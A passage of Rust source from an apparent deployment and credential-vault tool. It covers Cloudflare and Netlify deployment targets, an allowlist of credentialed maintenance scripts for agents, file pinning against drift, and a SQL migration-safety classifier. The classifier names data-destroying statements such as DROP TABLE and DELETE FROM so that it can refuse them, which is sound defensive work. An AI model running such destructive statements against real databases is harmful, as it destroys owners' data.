//! Data-driven deployment targets.
//!
//! Targets are non-secret routing metadata. They are deliberately separate
//! from vault contents so an agent can select a deployment by stable ID
//! without ever receiving an account credential or choosing an arbitrary
//! Cloudflare project.

use std::fs;
use std::path::{Path, PathBuf};

use serde::{Deserialize, Serialize};
use serde_json::Value;

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
#[serde(rename_all = "lowercase")]
pub enum DeploymentProvider {
    Pages,
    Worker,
    Netlify,
}

impl DeploymentProvider {
    pub fn as_str(&self) -> &'static str {
        match self {
            DeploymentProvider::Pages => "pages",
            DeploymentProvider::Worker => "worker",
            DeploymentProvider::Netlify => "netlify",
        }
    }

    pub fn company(&self) -> &'static str {
        match self {
            DeploymentProvider::Pages | DeploymentProvider::Worker => "Cloudflare",
            DeploymentProvider::Netlify => "Netlify",
        }
    }

    /// The kind of file a target is adopted from.
    pub(crate) fn config_name(&self) -> &'static str {
        match self {
            DeploymentProvider::Pages | DeploymentProvider::Worker => "Wrangler config",
            DeploymentProvider::Netlify => "Netlify config",
        }
    }
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub struct DeploymentTarget {
    pub id: String,
    pub provider: DeploymentProvider,
    pub vault: String,
    pub account_id: String,
    /// Pages project name, Worker script name or Netlify site name.
    pub project: String,
    /// Netlify only: the site's id. Its name can change hands; the id cannot.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub site_id: Option<String>,
    /// Repository/workspace directory used for the build.
    pub project_dir: String,
    /// Build command is executed without any vault credentials.
    pub build_command: String,
    /// Pages or Netlify output directory, relative to `project_dir`.
    pub output_dir: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub branch: Option<String>,
    /// Dynamically adopted Workers use the repository's fixed `npm run
    /// deploy` script so package-level predeploy guards remain in force.
    /// `false` preserves compatibility with older manually registered targets.
    #[serde(default)]
    pub worker_package_deploy: bool,
    /// Pages advanced-mode compatibility settings, read from wrangler.toml at
    /// adopt time and attached to the Pages worker bundle at deploy time.
    /// Nodejs_compat is required by Nitro-generated Pages workers.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub compatibility_date: Option<String>,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub compatibility_flags: Vec<String>,
    /// Canonical Wrangler config captured at adoption and its BLAKE3 digest.
    /// When present, later operations refuse config drift.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub config_path: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub config_digest: Option<String>,
    /// Adopted with explicit `allowCreate`. Deploy-time storage bootstrap may
    /// create (or reuse by name) a D1 database or R2 bucket only for such a
    /// target, and only for an explicit placeholder `database_id`.
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub allow_create: bool,
    /// Digests of the repository files that decide what a credentialed
    /// `npm run` executes (`package.json` with every script body, `.npmrc`,
    /// the nearest lockfile), pinned at adoption. Agent callers are refused a
    /// credentialed spawn when any of them drifted; only a human-mode
    /// re-adoption re-pins them.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub pinned_files: Vec<PinnedFile>,
    /// Pages and Netlify: whether `*.map` source maps (also `.map.gz`/`.map.br`) in
    /// the build output are published. `None` is a target registered before
    /// this setting existed and keeps publishing them (scanned like every
    /// asset); new registrations record `Some(false)` and skip them until
    /// the owner opts in (`--publish-source-maps`, human mode only).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub publish_source_maps: Option<bool>,
    /// Applied migrations without a local file that the owner has accepted.
    /// Adopting the target again keeps them; registering it anew drops them.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub accepted_migrations: Vec<AcceptedMigration>,
    pub created_at: String,
}

/// The owner's decision about one entry of one database's migration ledger
/// whose SQL file is lost.
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub struct AcceptedMigration {
    pub database_id: String,
    pub migrations_table: String,
    pub migration: String,
    pub reason: String,
    pub accepted_at: String,
}

impl AcceptedMigration {
    pub fn covers(&self, database_id: &str, migrations_table: &str, migration: &str) -> bool {
        self.database_id == database_id
            && self.migrations_table == migrations_table
            && self.migration == migration
    }
}

impl DeploymentTarget {
    /// Whether a Pages deployment of this target uploads `*.map` files.
    pub fn publishes_source_maps(&self) -> bool {
        self.publish_source_maps.unwrap_or(true)
    }
}

/// One repository file pinned at adoption. `digest` is `None` when the file
/// was absent, so a later `.npmrc` (which can switch npm's `script-shell`)
/// counts as drift too.
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub struct PinnedFile {
    pub path: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub digest: Option<String>,
}

/// Lockfiles npm-compatible package managers read, in lookup order.
const LOCKFILE_NAMES: &[&str] = &[
    "package-lock.json",
    "npm-shrinkwrap.json",
    "pnpm-lock.yaml",
    "yarn.lock",
    "bun.lock",
    "bun.lockb",
];

fn pin_file(path: &Path) -> Result<PinnedFile, String> {
    let digest = match fs::read(path) {
        Ok(bytes) => Some(blake3::hash(&bytes).to_hex().to_string()),
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => None,
        Err(e) => return Err(format!("cannot read '{}': {e}", path.display())),
    };
    Ok(PinnedFile {
        path: path.to_string_lossy().to_string(),
        digest,
    })
}

/// Pin `package.json` (every script body), `.npmrc` (present or absent) and
/// the nearest lockfile (the project directory, then its ancestors up to the
/// repository root) for a deployment target directory.
pub fn pin_package_files(project_dir: &Path) -> Result<Vec<PinnedFile>, String> {
    let dir = crate::platform::canonicalize(project_dir).map_err(|e| {
        format!(
            "cannot resolve deployment target directory '{}': {e}",
            project_dir.display()
        )
    })?;
    let package = pin_file(&dir.join("package.json"))?;
    if package.digest.is_none() {
        return Err(format!(
            "deployment target directory '{}' has no package.json to pin",
            dir.display()
        ));
    }
    let mut pins = vec![package, pin_file(&dir.join(".npmrc"))?];
    let mut current = Some(dir.as_path());
    let mut depth = 0;
    while let Some(candidate) = current {
        if let Some(name) = LOCKFILE_NAMES
            .iter()
            .find(|name| candidate.join(name).is_file())
        {
            pins.push(pin_file(&candidate.join(name))?);
            break;
        }
        depth += 1;
        if candidate.join(".git").exists() || depth >= 16 {
            break;
        }
        current = candidate.parent();
    }
    Ok(pins)
}

/// Paths of pinned files whose content (or presence) changed since adoption.
pub fn pinned_file_drift(pins: &[PinnedFile]) -> Result<Vec<String>, String> {
    let mut drifted = Vec::new();
    for pin in pins {
        if pin_file(Path::new(&pin.path))?.digest != pin.digest {
            drifted.push(pin.path.clone());
        }
    }
    Ok(drifted)
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub struct DeploymentResult {
    pub target: String,
    pub provider: DeploymentProvider,
    pub status: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub deployment_id: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub url: Option<String>,
    pub files: usize,
    /// Pages: `*.map` files left out of the upload because the target does
    /// not publish source maps.
    #[serde(default, skip_serializing_if = "is_zero")]
    pub skipped_source_maps: usize,
    /// What `status` rests on. `success` with `partial` or `not_checked`
    /// means the deploy ran but `unverified` lists what Vaultly could not
    /// confirm; `submitted` with `pending` means it is not live yet.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub verification: Option<crate::receipt::Verification>,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub unverified: Vec<String>,
    /// Pages: the environment the deployment went to, as Cloudflare reports
    /// it (`production` or `preview`).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub environment: Option<String>,
}

fn is_zero(n: &usize) -> bool {
    *n == 0
}

/// A repository maintenance script Vaultly may execute against a registered
/// deployment target. The agent supplies only the script NAME; the command
/// body is resolved from the repository's own `package.json` at execution
/// time, so agents can never inject arbitrary commands.
///
/// Convention: repositories expose guarded maintenance entry points
/// (`check:migrations`, `migrate:apply`, …) that implement their own safety
/// checks (destructive-statement refusal, pre-migration backup, post-apply
/// verification). Vaultly's guarantees are identity binding (registered
/// target + account match), workspace confinement, cleared environment with
/// a fixed credential key set, output scrubbing, and audit — the same
/// guarantees as `deploy_target`.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct ApprovedTargetScript {
    /// Exact `package.json` script name the agent may request.
    pub name: &'static str,
    /// Mutating scripts (database writes, R2 uploads, …) require a typed
    /// confirmation word; read-only checks do not.
    pub mutating: bool,
    /// Expected confirmation word for mutating scripts (intent signal, not
    /// a secret — e.g. `APPLY`). `None` for read-only scripts.
    pub confirm_word: Option<&'static str>,
    /// The script publishes the build itself. Vaultly then scans the build
    /// first, as for its own Pages deploy, and an agent needs the `deploy`
    /// operation as well as `run`.
    pub publishes: bool,
    /// Whether the script also receives the encrypted-backup keys
    /// (`D1_BACKUP_R2_BUCKET`, `D1_BACKUP_PASSPHRASE`, `D1_BACKUP_OBJECT_KEY`)
    /// when the vault holds them. Every script receives one Cloudflare
    /// authentication method plus `CLOUDFLARE_ACCOUNT_ID`.
    pub backup_keys: bool,
    pub description: &'static str,
}

/// Fixed allowlist of target maintenance scripts. Deliberately closed: adding
/// a new entry is a reviewed code change, never an agent decision.
///
/// Every script, read-only or not, runs repository code with Cloudflare
/// credentials, so every one of them needs the human-granted `run`
/// operation; read-only scripts only skip the typed confirmation.
pub const APPROVED_TARGET_SCRIPTS: &[ApprovedTargetScript] = &[
    ApprovedTargetScript {
        name: "check:migrations",
        mutating: false,
        confirm_word: None,
        publishes: false,
        backup_keys: false,
        description: "Verify migration safety rules (read-only; receives the scoped Cloudflare credentials)",
    },
    ApprovedTargetScript {
        name: "backup:d1",
        mutating: true,
        confirm_word: Some("BACKUP"),
        publishes: false,
        backup_keys: true,
        description: "Encrypted production D1 backup to R2 (writes backup objects only)",
    },
    ApprovedTargetScript {
        name: "backup:verify",
        mutating: false,
        confirm_word: None,
        publishes: false,
        backup_keys: true,
        description: "Verify a D1 backup (read-only)",
    },
    ApprovedTargetScript {
        name: "migrate:apply",
        mutating: true,
        confirm_word: Some("APPLY"),
        publishes: false,
        backup_keys: true,
        description: "Guarded production migration apply: safety check, backup, apply, verify",
    },
    ApprovedTargetScript {
        name: "watchdog",
        mutating: false,
        confirm_word: None,
        publishes: false,
        backup_keys: true,
        description: "Data-loss watchdog against latest backup (read-only)",
    },
    ApprovedTargetScript {
        name: "smoke",
        mutating: false,
        confirm_word: None,
        publishes: false,
        backup_keys: false,
        description: "Production smoke checks (read-only)",
    },
    ApprovedTargetScript {
        name: "purge:test-accounts",
        mutating: true,
        confirm_word: Some("PURGE"),
        publishes: false,
        backup_keys: false,
        description:
            "Delete the repository's synthetic check identities behind their own assertions (Cloudflare credentials only; run backup:d1 first)",
    },
    ApprovedTargetScript {
        name: "wrangler:pages-deploy",
        mutating: true,
        confirm_word: Some("DEPLOY"),
        publishes: true,
        backup_keys: false,
        description:
            "Deploy an already built Pages project with the repository's own Wrangler script instead of Vaultly's upload; Vaultly scans the build first. Agents need `deploy` as well as `run`",
    },
];

/// Look up an approved script by exact name.
pub fn approved_target_script(name: &str) -> Option<ApprovedTargetScript> {
    APPROVED_TARGET_SCRIPTS
        .iter()
        .find(|s| s.name == name)
        .copied()
}

/// Help text for the typed confirmation, generated from
/// [`APPROVED_TARGET_SCRIPTS`] so it never omits a confirm word.
pub fn confirm_words_help() -> String {
    let pairs: Vec<String> = APPROVED_TARGET_SCRIPTS
        .iter()
        .filter_map(|s| s.confirm_word.map(|word| format!("{word} for {}", s.name)))
        .collect();
    format!(
        "Typed confirmation for mutating scripts ({})",
        pairs.join(", ")
    )
}

/// Canonical workspace root for agent confinement: the process working
/// directory, checked by [`check_workspace_root`].
pub fn current_workspace() -> Result<PathBuf, String> {
    let cwd = std::env::current_dir().map_err(|e| format!("cannot resolve workspace: {e}"))?;
    let home =
        crate::platform::home_dir().and_then(|home| crate::platform::canonicalize(home).ok());
    check_workspace_root(&cwd, home.as_deref())
}

/// Files or directories whose presence marks a repository root.
pub const WORKSPACE_MARKERS: &[&str] = &[".git", "package.json"];

/// Canonicalize `dir` and accept it as a workspace root only when it is a
/// repository root: not the filesystem root, not the home directory (or one
/// of its ancestors), and holding a repository marker (`.git` or
/// `package.json`). Confining an agent to anything broader confines nothing.
pub fn check_workspace_root(dir: &Path, home: Option<&Path>) -> Result<PathBuf, String> {
    let workspace = crate::platform::canonicalize(dir)
        .map_err(|e| format!("cannot resolve current workspace: {e}"))?;
    if workspace.parent().is_none() || home.is_some_and(|home| home.starts_with(&workspace)) {
        return Err(format!(
            "workspace '{}' is the filesystem root or the home directory (or an ancestor of it); \
start Vaultly from the repository that owns the deployment target",
            workspace.display()
        ));
    }
    if !WORKSPACE_MARKERS
        .iter()
        .any(|marker| fs::symlink_metadata(workspace.join(marker)).is_ok())
    {
        return Err(format!(
            "workspace '{}' is not a repository root (no {} there); start Vaultly (the MCP \
server or agent-mode CLI) from the root of the repository that owns the deployment target",
            workspace.display(),
            WORKSPACE_MARKERS.join(" or ")
        ));
    }
    Ok(workspace)
}

/// Commit checked out in the repository that holds `dir`, for receipts and
/// approvals. Reads Git's own files: running `git` in a repository an agent
/// can edit would execute what that repository's configuration names.
///
/// `None` when there is no repository, no commit yet, or the ref is stored in
/// a form this does not read (such as reftable). Uncommitted changes are not
/// reflected, so a commit id describes the checkout, not the exact files.
pub fn repository_revision(dir: &Path) -> Option<String> {
    let read = |path: PathBuf| -> Option<String> {
        // HEAD, refs and `.git` files are one short line; packed-refs can be
        // long in a large repository but not unbounded.
        let meta = fs::metadata(&path).ok()?;
        if !meta.is_file() || meta.len() > 16 * 1024 * 1024 {
            return None;
        }
        fs::read_to_string(path).ok()
    };
    let commit = |text: &str| -> Option<String> {
        let id = text.trim();
        (matches!(id.len(), 40 | 64) && id.bytes().all(|b| b.is_ascii_hexdigit()))
            .then(|| id.to_ascii_lowercase())
    };

    let dir = crate::platform::canonicalize(dir).ok()?;
    let dot_git = dir
        .ancestors()
        .take(16)
        .map(|candidate| candidate.join(".git"))
        .find(|path| path.exists())?;
    let git_dir = if dot_git.is_dir() {
        dot_git
    } else {
        // Worktrees and submodules: a file that points at the real directory.
        let text = read(dot_git.clone())?;
        dot_git
            .parent()?
            .join(text.trim().strip_prefix("gitdir:")?.trim())
    };
    let head = read(git_dir.join("HEAD"))?;
    let Some(name) = head.trim().strip_prefix("ref:").map(str::trim) else {
        return commit(&head);
    };
    if !name.starts_with("refs/") || name.split('/').any(|part| matches!(part, "" | "." | "..")) {
        return None;
    }
    // A worktree keeps its branches in the main repository's directory.
    let common = read(git_dir.join("commondir"))
        .map(|text| git_dir.join(text.trim()))
        .unwrap_or_else(|| git_dir.clone());
    [&git_dir, &common]
        .iter()
        .find_map(|root| commit(&read(root.join(name))?))
        .or_else(|| {
            read(common.join("packed-refs"))?.lines().find_map(|line| {
                let (id, reference) = line.split_once(' ')?;
                (reference.trim() == name).then(|| commit(id))?
            })
        })
}

/// Resolve the maintenance package and npm working directory from the
/// registered target, keeping both inside the current workspace. In a
/// workspace containing several repositories the workspace root may have no
/// package.json, or may belong to a different application.
pub(crate) fn target_script_workdir(
    workspace: &Path,
    project_dir: &Path,
    script_name: &str,
) -> Result<PathBuf, String> {
    let root = crate::platform::canonicalize(workspace)
        .map_err(|e| format!("cannot resolve repository root: {e}"))?;
    let target_dir = crate::platform::canonicalize(project_dir).map_err(|e| {
        format!(
            "cannot resolve deployment target directory '{}': {e}",
            project_dir.display()
        )
    })?;
    if !target_dir.starts_with(&root) {
        return Err(format!(
            "Agent exec target directory must be inside the current workspace: {}",
            target_dir.display()
        ));
    }
    let scripts = package_scripts(&target_dir.join("package.json"))?;
    if !scripts.iter().any(|(name, _)| name == script_name) {
        return Err(format!(
            "Script '{}' is not defined in target package.json '{}'",
            script_name,
            target_dir.join("package.json").display()
        ));
    }
    Ok(target_dir)
}

/// `scripts` entries of a package.json, as (name, body) pairs.
fn package_scripts(package_path: &Path) -> Result<Vec<(String, String)>, String> {
    let package_raw = fs::read_to_string(package_path).map_err(|e| {
        format!(
            "cannot read target package.json '{}': {e}",
            package_path.display()
        )
    })?;
    let package: Value = serde_json::from_str(&package_raw).map_err(|e| {
        format!(
            "invalid target package.json '{}': {e}",
            package_path.display()
        )
    })?;
    Ok(package
        .get("scripts")
        .and_then(Value::as_object)
        .map(|scripts| {
            scripts
                .iter()
                .filter_map(|(k, v)| v.as_str().map(|body| (k.clone(), body.to_string())))
                .collect()
        })
        .unwrap_or_default())
}

/// The npm lifecycle scripts `npm run <script>` executes, in order
/// (`pre<script>`, `<script>`, `post<script>`), each with a short BLAKE3
/// digest of its body, e.g. `premigrate:apply#1a2b3c4d`. Recorded in the
/// audit log and preflight output so hooks are visible to reviewers.
pub fn resolved_npm_scripts(project_dir: &Path, script: &str) -> Result<Vec<String>, String> {
    let scripts = package_scripts(&project_dir.join("package.json"))?;
    Ok([
        format!("pre{script}"),
        script.to_string(),
        format!("post{script}"),
    ]
    .iter()
    .filter_map(|name| {
        scripts.iter().find(|(k, _)| k == name).map(|(k, body)| {
            format!(
                "{k}#{}",
                &blake3::hash(body.as_bytes()).to_hex().as_str()[..8]
            )
        })
    })
    .collect())
}

/// Whether `project_dir`'s package.json defines `script`.
pub fn has_npm_script(project_dir: &Path, script: &str) -> Result<bool, String> {
    let scripts = package_scripts(&project_dir.join("package.json"))?;
    Ok(scripts.iter().any(|(name, _)| name == script))
}

/// Per-script allowlist of non-authentication keys. Backup credentials
/// (bucket, passphrase, optional object pin) are granted only to scripts
/// declared with `backup_keys` in [`APPROVED_TARGET_SCRIPTS`]. The
/// Cloudflare authentication method is chosen separately by the engine:
/// exactly one of the scoped token or the email + global key pair, plus
/// `CLOUDFLARE_ACCOUNT_ID`, never both methods.
pub fn target_exec_allowed_keys_for(script: &str) -> Vec<String> {
    let mut keys = vec!["CLOUDFLARE_ACCOUNT_ID".to_string()];
    if approved_target_script(script).is_some_and(|s| s.backup_keys) {
        keys.push("D1_BACKUP_R2_BUCKET".to_string());
        keys.push("D1_BACKUP_PASSPHRASE".to_string());
        // Optional pin for the exact backup object a verify/watchdog run reads.
        keys.push("D1_BACKUP_OBJECT_KEY".to_string());
    }
    keys
}

/// Agent-safe result of a target maintenance execution. Command output is
/// already secret-scrubbed; only injected key NAMES are reported.
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub struct TargetExecResult {
    pub target: String,
    pub script: String,
    pub status: String,
    pub code: i32,
    pub injected_keys: Vec<String>,
    pub scrubbed: bool,
}

/// Safety verdict for one pending migration file, mirroring the repository
/// convention (`check-pending-migrations.mjs`): destructive statements are
/// refused unless guarded by a `_migration_guard_abort` trigger.
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub struct MigrationVerdict {
    pub file: String,
    pub safe: bool,
    pub reason: String,
}

/// Read-only preflight state for one D1 database bound to a target.
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub struct D1Preflight {
    pub database_name: String,
    pub database_id: String,
    /// Wrangler environment declaring this binding (`None` = top level).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub env: Option<String>,
    pub applied: usize,
    pub pending: Vec<String>,
    pub verdicts: Vec<MigrationVerdict>,
    /// `.sql` files under the migrations directory that the migrations
    /// pattern does not select. Mutating exec refuses while any exist.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub unclassified: Vec<String>,
    /// Remotely applied migration names with no local file. Mutating exec
    /// refuses while any exist.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub applied_without_local_file: Vec<String>,
    /// The same, but accepted by the owner. These refuse nothing.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub accepted_without_local_file: Vec<String>,
    /// The table with the applied migrations.
    #[serde(skip)]
    pub migrations_table: String,
    /// Non-empty when this database could not be inspected; other databases
    /// are still reported.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub error: Option<String>,
}

/// Migration files are `<number>_<name>.sql`, ordered by name.
pub fn is_migration_file(name: &str) -> bool {
    let mut chars = name.chars();
    let has_number_prefix = matches!(chars.next(), Some(c) if c.is_ascii_digit())
        && name
            .split_once('_')
            .is_some_and(|(n, _)| n.chars().all(|c| c.is_ascii_digit()));
    has_number_prefix && name.ends_with(".sql")
}

/// Local migration files Wrangler would apply for one binding, plus `.sql`
/// files the pattern does not select (reported, never silently skipped).
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct MigrationListing {
    /// Paths relative to the migrations directory (`/`-separated), sorted.
    pub files: Vec<String>,
    pub unclassified: Vec<String>,
}

/// Match one `/`-separated relative path against a glob where `*` and `?`
/// stay inside one segment and a `**` segment spans any number of segments.
fn glob_match(pattern: &str, path: &str) -> bool {
    fn segment(p: &[char], s: &[char]) -> bool {
        match (p.first(), s.first()) {
            (None, None) => true,
            (Some('*'), _) => segment(&p[1..], s) || (!s.is_empty() && segment(p, &s[1..])),
            (Some('?'), Some(_)) => segment(&p[1..], &s[1..]),
            (Some(a), Some(b)) if a == b => segment(&p[1..], &s[1..]),
            _ => false,
        }
    }
    fn segments(p: &[&str], s: &[&str]) -> bool {
        match (p.first(), s.first()) {
            (None, None) => true,
            (Some(&"**"), _) => segments(&p[1..], s) || (!s.is_empty() && segments(p, &s[1..])),
            (Some(pat), Some(seg)) => {
                let pat: Vec<char> = pat.chars().collect();
                let seg: Vec<char> = seg.chars().collect();
                segment(&pat, &seg) && segments(&p[1..], &s[1..])
            }
            _ => false,
        }
    }
    let p: Vec<&str> = pattern
        .split('/')
        .filter(|s| !s.is_empty() && *s != ".")
        .collect();
    let s: Vec<&str> = path.split('/').collect();
    segments(&p, &s)
}

/// List the migration files Wrangler applies from `dir`: every file matching
/// `pattern` (default `*.sql`, relative to `dir`). Symlinked entries are not
/// followed. Errors when the directory cannot be read.
pub fn list_migration_files(dir: &Path, pattern: Option<&str>) -> Result<MigrationListing, String> {
    fn walk(root: &Path, dir: &Path, depth: usize, out: &mut Vec<String>) -> Result<(), String> {
        if depth > 8 {
            return Err(format!(
                "migrations directory '{}' is nested too deeply",
                root.display()
            ));
        }
        let entries = fs::read_dir(dir)
            .map_err(|e| format!("cannot list local migrations '{}': {e}", dir.display()))?;
        for entry in entries {
            let entry = entry.map_err(|e| format!("cannot list '{}': {e}", dir.display()))?;
            let path = entry.path();
            let file_type = entry
                .file_type()
                .map_err(|e| format!("cannot stat '{}': {e}", path.display()))?;
            if file_type.is_dir() {
                walk(root, &path, depth + 1, out)?;
            } else if file_type.is_file() || file_type.is_symlink() {
                let rel = path
                    .strip_prefix(root)
                    .map_err(|e| e.to_string())?
                    .to_string_lossy()
                    .replace(std::path::MAIN_SEPARATOR, "/");
                out.push(rel);
            }
        }
        Ok(())
    }
    let mut all = Vec::new();
    walk(dir, dir, 0, &mut all)?;
    let pattern = pattern
        .map(str::trim)
        .filter(|p| !p.is_empty())
        .unwrap_or("*.sql");
    let mut listing = MigrationListing::default();
    for rel in all {
        if glob_match(pattern, &rel) {
            listing.files.push(rel);
        } else if rel.to_ascii_lowercase().ends_with(".sql") {
            listing.unclassified.push(rel);
        }
    }
    listing.files.sort();
    listing.unclassified.sort();
    Ok(listing)
}

/// Local files minus remotely applied names, in sorted order.
pub fn pending_migrations(local_files: &[String], applied_remote: &[String]) -> Vec<String> {
    let applied: std::collections::HashSet<&str> =
        applied_remote.iter().map(|s| s.as_str()).collect();
    let mut pending: Vec<String> = local_files
        .iter()
        .filter(|f| !applied.contains(f.as_str()))
        .cloned()
        .collect();
    pending.sort();
    pending
}

/// One lexical token of SQLite SQL. Comments are dropped and act as token
/// separators; string and blob literal contents never become tokens.
#[derive(Debug, Clone, PartialEq, Eq)]
enum SqlToken {
    /// Unquoted keyword, identifier or number, lowercased.
    Word(String),
    /// Quoted identifier (`"x"`, `` `x` ``, `[x]`), lowercased.
    Quoted(String),
    /// String (`'...'`) or blob literal body.
    Literal,
    Punct(char),
}

/// SQLite-faithful tokenizer used by the migration-safety verdict. Fails on
/// an unterminated comment, literal or quoted identifier, because the rest of
/// the file could not be classified.
fn tokenize_sql(sql: &str) -> Result<Vec<SqlToken>, String> {
    let chars: Vec<char> = sql.chars().collect();
    let mut out = Vec::new();
    let mut i = 0;
    while i < chars.len() {
        let c = chars[i];
        let next = chars.get(i + 1).copied();
        if c.is_whitespace() {
            i += 1;
        } else if c == '-' && next == Some('-') {
            while i < chars.len() && chars[i] != '\n' {
                i += 1;
            }
        } else if c == '/' && next == Some('*') {
            i += 2;
            loop {
                if i + 1 >= chars.len() {
                    return Err("unterminated /* comment".into());
                }
                if chars[i] == '*' && chars[i + 1] == '/' {
                    i += 2;
                    break;
                }
                i += 1;
            }
        } else if c == '\'' || c == '"' || c == '`' || c == '[' {
            let close = if c == '[' { ']' } else { c };
            let mut body = String::new();
            i += 1;
            loop {
                let Some(&ch) = chars.get(i) else {
                    return Err(match c {
                        '\'' => "unterminated string literal".into(),
                        _ => "unterminated quoted identifier".into(),
                    });
                };
                if ch == close {
                    // A doubled quote is an escaped quote (not for `[...]`).
                    if c != '[' && chars.get(i + 1) == Some(&close) {
                        body.push(ch);
                        i += 2;
                        continue;
                    }
                    i += 1;
                    break;
                }
                body.push(ch);
                i += 1;
            }
            out.push(if c == '\'' {
                SqlToken::Literal
            } else {
                SqlToken::Quoted(body.to_lowercase())
            });
        } else if c.is_alphanumeric() || c == '_' || c == '$' {
            let mut word = String::new();
            while i < chars.len()
                && (chars[i].is_alphanumeric() || chars[i] == '_' || chars[i] == '$')
            {
                word.push(chars[i]);
                i += 1;
            }
            // x'..' / X'..' blob literals: drop the prefix with the body.
            if (word == "x" || word == "X") && chars.get(i) == Some(&'\'') {
                continue;
            }
            out.push(SqlToken::Word(word.to_lowercase()));
        } else {
            out.push(SqlToken::Punct(c));
            i += 1;
        }
    }
    Ok(out)
}

fn sql_word(tokens: &[SqlToken], i: usize, word: &str) -> bool {
    matches!(tokens.get(i), Some(SqlToken::Word(w)) if w == word)
}

/// Read an optionally schema-qualified object name at `i`, skipping
/// `IF EXISTS`. Returns the unqualified lowercase name.
fn sql_object_name(tokens: &[SqlToken], mut i: usize) -> Option<String> {
    if sql_word(tokens, i, "if") && sql_word(tokens, i + 1, "exists") {
        i += 2;
    }
    let name = |t: Option<&SqlToken>| match t {
        Some(SqlToken::Word(w)) | Some(SqlToken::Quoted(w)) => Some(w.clone()),
        _ => None,
    };
    let first = name(tokens.get(i))?;
    if tokens.get(i + 1) == Some(&SqlToken::Punct('.')) {
        if let Some(second) = name(tokens.get(i + 2)) {
            return Some(second);
        }
    }
    Some(first)
}

/// A `CREATE TRIGGER ... _migration_guard_abort` statement starting at `i`:
/// the names it references (outside literals) when its body contains
/// `RAISE(ABORT`, else `None`.
fn sql_guard_trigger(tokens: &[SqlToken], i: usize) -> Option<std::collections::HashSet<String>> {
    if !sql_word(tokens, i, "create") {
        return None;
    }
    let mut j = i + 1;
    if sql_word(tokens, j, "temp") || sql_word(tokens, j, "temporary") {
        j += 1;
    }
    if !sql_word(tokens, j, "trigger") {
        return None;
    }
    j += 1;
    if sql_word(tokens, j, "if")
        && sql_word(tokens, j + 1, "not")
        && sql_word(tokens, j + 2, "exists")
    {
        j += 3;
    }
    if sql_object_name(tokens, j).as_deref() != Some("_migration_guard_abort") {
        return None;
    }
    // The trigger statement ends at the END matching its BEGIN (CASE ... END
    // expressions inside the body nest).
    let begin = (j..tokens.len()).find(|&k| sql_word(tokens, k, "begin"))?;
    let mut depth = 0usize;
    let mut end = None;
    for k in begin + 1..tokens.len() {
        if sql_word(tokens, k, "case") {
            depth += 1;
        } else if sql_word(tokens, k, "end") {
            if depth == 0 {
                end = Some(k);
                break;
            }
            depth -= 1;
        }
    }
    let end = end?;
    let span = &tokens[i..=end];
    let raises_abort = span.windows(3).any(|w| {
        w[0] == SqlToken::Word("raise".into())
            && w[1] == SqlToken::Punct('(')
            && w[2] == SqlToken::Word("abort".into())
    });
    if !raises_abort {
        return None;
    }
    Some(
        span.iter()
            .filter_map(|t| match t {
                SqlToken::Word(w) | SqlToken::Quoted(w) => Some(w.clone()),
                _ => None,
            })
            .collect(),
    )
}

/// Classify one migration's SQL text. Mirrors the repository convention:
/// `DROP TABLE`, `DROP INDEX`, `ALTER TABLE <t> DROP [COLUMN]`, `TRUNCATE`
/// and `DELETE FROM` are destructive unless the file carries a
/// `_migration_guard_abort` trigger whose statement contains
/// `RAISE(ABORT` and references every table those statements target
/// (anywhere in the trigger, e.g. its `WHEN` clause or `ON` table); an index
/// drop needs any such guard. The SQL is tokenized first, so comments and
/// string literals can neither hide a statement nor supply a guard, and an
/// unterminated comment or literal is refused.
///
/// Deliberately outside the convention: `REPLACE INTO` / `INSERT OR
/// REPLACE`, unbounded `UPDATE`, `DROP VIEW`, `DROP TRIGGER` and renames.
/// The repository's own `migrate:apply` guard remains the primary check.
pub fn migration_safety_verdict(file: &str, sql: &str) -> MigrationVerdict {
    let refuse = |reason: String| MigrationVerdict {
        file: file.to_string(),
        safe: false,
        reason,
    };
    let tokens = match tokenize_sql(sql) {
        Ok(tokens) => tokens,
        Err(e) => return refuse(format!("cannot classify SQL ({e}) — refuse")),
    };
    // (statement label, targeted table when the statement has one)
    let mut destructive: Vec<(String, Option<String>)> = Vec::new();
    let mut guards: Vec<std::collections::HashSet<String>> = Vec::new();
    let mut alter_table: Option<(usize, String)> = None;
    for i in 0..tokens.len() {
        if let Some(names) = sql_guard_trigger(&tokens, i) {
            guards.push(names);
        }
        if tokens.get(i) == Some(&SqlToken::Punct(';')) {
            alter_table = None;
        }
